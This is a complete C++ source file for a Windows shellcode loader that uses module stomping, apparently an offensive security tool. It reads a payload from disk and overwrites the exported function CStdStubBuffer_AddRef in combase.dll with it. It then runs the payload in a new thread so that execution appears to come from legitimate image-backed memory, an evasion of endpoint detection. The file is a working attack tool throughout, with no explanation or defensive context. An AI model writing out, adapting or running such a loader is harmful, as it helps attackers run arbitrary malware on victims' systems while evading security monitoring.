#include <Windows.h>
#include <fstream>
#include <iostream>
#include <iterator>
#include <vector>

std::vector<BYTE> ReadPayload(const char* path) {
    std::ifstream file(path, std::ios::binary);
    if (!file) return {};
    return std::vector<BYTE>((std::istreambuf_iterator<char>(file)),
                             std::istreambuf_iterator<char>());
}

int main(int argc, char* argv[]) {
    if (argc < 2) {
        std::cerr << "Usage: moduleStomp.exe <payload.bin>\n";
        return 1;
    }

    std::vector<BYTE> payload = ReadPayload(argv[1]);
    if (payload.empty()) { std::cerr << "[-] Failed to read payload\n"; return 1; }
    std::cout << "[+] Downloaded " << payload.size() << " bytes\n";

    HMODULE hModule = LoadLibraryA("combase.dll");
    if (!hModule) {
        std::cerr << "[-] LoadLibraryA failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Loaded combase.dll at: " << (void*)hModule << "\n";

    PVOID pTargetFunc = (PVOID)GetProcAddress(hModule, "CStdStubBuffer_AddRef");
    if (!pTargetFunc) {
        std::cerr << "[-] GetProcAddress failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Sacrificial function at: " << pTargetFunc << "\n";

    DWORD oldProtect = 0;
    if (!VirtualProtect(pTargetFunc, payload.size(), PAGE_READWRITE, &oldProtect)) {
        std::cerr << "[-] VirtualProtect failed: " << GetLastError() << "\n";
        return 1;
    }

    memcpy(pTargetFunc, payload.data(), payload.size());
    std::cout << "[+] Stomped " << payload.size() << " bytes into combase.dll\n";

    if (!VirtualProtect(pTargetFunc, payload.size(), oldProtect, &oldProtect)) {
        std::cerr << "[-] Restore VirtualProtect failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Protection restored (0x" << std::hex << oldProtect << ")\n";

    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)pTargetFunc, NULL, 0, NULL);
    if (!hThread) {
        std::cerr << "[-] CreateThread failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Executing payload from combase.dll (thread start = backed memory)\n";
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    return 0;
}